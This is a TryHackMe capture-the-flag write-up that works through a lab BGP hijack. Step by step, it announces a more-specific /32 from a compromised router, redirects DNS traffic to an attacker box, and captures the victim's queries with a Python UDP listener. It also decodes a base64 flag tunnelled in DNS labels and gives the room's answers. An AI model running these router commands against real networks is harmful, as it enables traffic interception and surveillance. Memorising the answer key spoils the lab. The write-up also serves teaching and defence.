# Operation Reroute

**Platform:** TryHackMe
**Difficulty:** Medium
**Category:** Network / BGP hijacking + DNS interception

---

## Overview

We've popped a router implant inside a transit ISP ("TryRouteMe", AS1111) and want to spy on a VIP who *isn't even our customer*. The victim lives in a different AS and uses "Doogle's" public DNS at `10.10.10.10`. The twist: **two** servers answer on `10.10.10.10` — one in our AS (DNS1) and the legit one in AS3333 (DNS2). The victim currently reaches DNS2.

Because we control a BGP speaker, we can win that traffic with a classic **more-specific-prefix hijack**, then **re-point** it onto a box we actually have a shell on and read the victim's queries. The secret is being leaked inside those DNS lookups.

### Topology

| AS | Router | Hosts |
|----|--------|-------|
| AS1111 (ours) | TryRouteMe (`TTM-CORE-01`) | DNS1 `10.10.10.10`, Kali jumpbox `192.168.1.100` |
| AS2222 | TIWS | **Victim** `192.168.2.100` |
| AS3333 | NICENET | DNS2 `10.10.10.10` (legit) |

Access given: a Kali jumpbox (root), and SSH into the TTM router (`ttm` / a static lab password) which drops straight into an FRR vtysh CLI.

> All internal addresses (`10.10.10.10`, `192.168.x`, `10.1.1.x`, AS numbers) are the room's fixed lab topology. The per-deploy target IP is shown as `<target-ip>`.

---

## Step 1 — Reach the router

```bash
telnet <target-ip> 6001          # Kali jumpbox console
ssh ttm@192.168.1.1              # drops into FRR vtysh (TTM-CORE-01#)
```

The SSH session lands directly in the router CLI — no shell, no `sudo`, no pipes. Everything is native vtysh.

## Step 2 — Recon the BGP state

```
show ip bgp
show running-config
```

Key findings from the BGP table:

```
Network          Next Hop     ...  Path
10.10.10.0/24    10.1.1.2     ...  2222 3333 i   ← legit route to DNS2 (via AS2222→AS3333)
10.10.10.0/24    0.0.0.0      ...            i   ← our own /24
```

Both AS1111 and AS3333 advertise the **same `/24`** for `10.10.10.0/24`. Equal prefix length, equal AS-path length → it's a tie, and the victim happens to sit on DNS2.

The running-config shows three things that make the hijack possible:

- Local **AS 1111**, single eBGP peer `10.1.1.2` (AS2222).
- `no bgp enforce-first-as` and no RPKI enforcement — nobody is validating our origin.
- An **outbound prefix-list** `bgp-out` that only permits the exact `/24`:
  ```
  ip prefix-list bgp-out seq 10 permit 192.168.1.0/24
  ip prefix-list bgp-out seq 20 permit 10.10.10.0/24
  ```
  So to push a `/32` we have to whitelist it, and BGP needs a matching `/32` route to originate.

## Step 3 — Inject the more-specific hijack

```
configure terminal
ip route 10.10.10.10/32 eth2
ip prefix-list bgp-out seq 15 permit 10.10.10.10/32
router bgp 1111
address-family ipv4 unicast
network 10.10.10.10/32
exit-address-family
exit
end
```

- `ip route 10.10.10.10/32 eth2` — a static host route so the `network` statement has something to originate (eth2 is DNS1's segment).
- `prefix-list bgp-out seq 15` — lets the `/32` past the outbound filter to AS2222.
- `network 10.10.10.10/32` — originates it into BGP.

**Longest-prefix match is absolute** — a `/32` beats AS3333's `/24` every time, so AS2222 *must* send all `10.10.10.10` traffic to us, regardless of the earlier tie-breakers.

### Verify

```
show ip bgp 10.10.10.10/32
clear ip bgp 10.1.1.2 soft out
show ip bgp neighbors 10.1.1.2 advertised-routes
```

`advertised-routes` now lists `10.10.10.10/32` being sent to `10.1.1.2` — the hijack is live and AS2222 has a more-specific route pointing at AS1111.

## Step 4 — Re-point the traffic onto a box we control

DNS1 (`10.10.10.10`) only has **53 open — SSH is closed**, so we can't sniff on it:

```bash
nmap -Pn -p22,53 10.10.10.10
# 22/tcp closed ssh
# 53/tcp open   domain
```

No problem — we own the forwarding decision. Swap the `/32` next-hop from the real DNS1 to our Kali jumpbox:

```
ssh ttm@192.168.1.1
configure terminal
no ip route 10.10.10.10/32 eth2
ip route 10.10.10.10/32 192.168.1.100      # Kali
end
exit
```

The BGP advertisement to AS2222 is untouched (the `/32` route still exists, just forwards to us now), so the victim keeps routing into AS1111 — straight onto our box.

## Step 5 — Claim the IP and capture the query

On Kali, assign the hijacked address and listen. `tcpdump` wasn't installed, so a tiny Python UDP listener on `10.10.10.10:53` decodes the DNS question name directly:

```bash
sudo ip addr add 10.10.10.10/32 dev eth0

sudo python3 -c '
import socket
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.bind(("10.10.10.10",53))
print("listening on 10.10.10.10:53 ...")
while True:
    d,a=s.recvfrom(4096)
    i=12;p=[]
    while d[i]:
        l=d[i];p.append(d[i+1:i+1+l].decode("latin1"));i+=l+1
    print("from",a[0],"->",".".join(p))
'
```

(The DNS wire format is a 12-byte header then length-prefixed labels terminated by `0x00` — trivial to parse by hand.) Within seconds the victim's periodic query rolls in:

```
from 192.168.2.100 -> VEhNe0JHUF9pc19teV9taWRkbGVfbmFtZX0K.flag.sekureapp.thm
```

The internal domain the victim is resolving:

**Answer (internal domain):** `sekureapp.thm`

## The flag — DNS exfiltration

That leftmost label isn't a hostname, it's base64. The app is tunnelling its secret out through the subdomain of every lookup:

```bash
echo 'VEhNe0JHUF9pc19teV9taWRkbGVfbmFtZX0K' | base64 -d
```

> **`THM{BGP_is_my_middle_name}`**

---

## Answer summary

| Item | Value |
|------|-------|
| Internal domain (Q1) | `sekureapp.thm` |
| Flag | `THM{BGP_is_my_middle_name}` |

---

## Lessons

- **Shared/anycast-style IPs live or die by routing.** When two origins announce the same prefix, whoever announces *more specifically* wins. A single `/32` is all it takes to peel one host's traffic away from a legitimate `/24`.
- **BGP trusts what it's told.** No origin validation (RPKI), `no bgp enforce-first-as`, and a permissive neighbour = anyone with a router implant can originate someone else's space. The only speed bump here was an outbound prefix-list, and that was trivially amended from inside.
- **You don't need the destination box — just the next hop.** DNS1 was unreachable (SSH closed), but controlling the router let us forward its IP's traffic to a box we *did* own. Interception doesn't require compromising the endpoint, only the path.
- **DNS is a covert channel.** Encoding data into subdomain labels (`<base64>.flag.domain.thm`) smuggles secrets out in "normal-looking" lookups — which is exactly why outbound DNS deserves monitoring.
- **Defence:** deploy RPKI ROAs + origin validation, filter/monitor more-specific announcements, and alert on DNS queries with high-entropy or oversized labels.
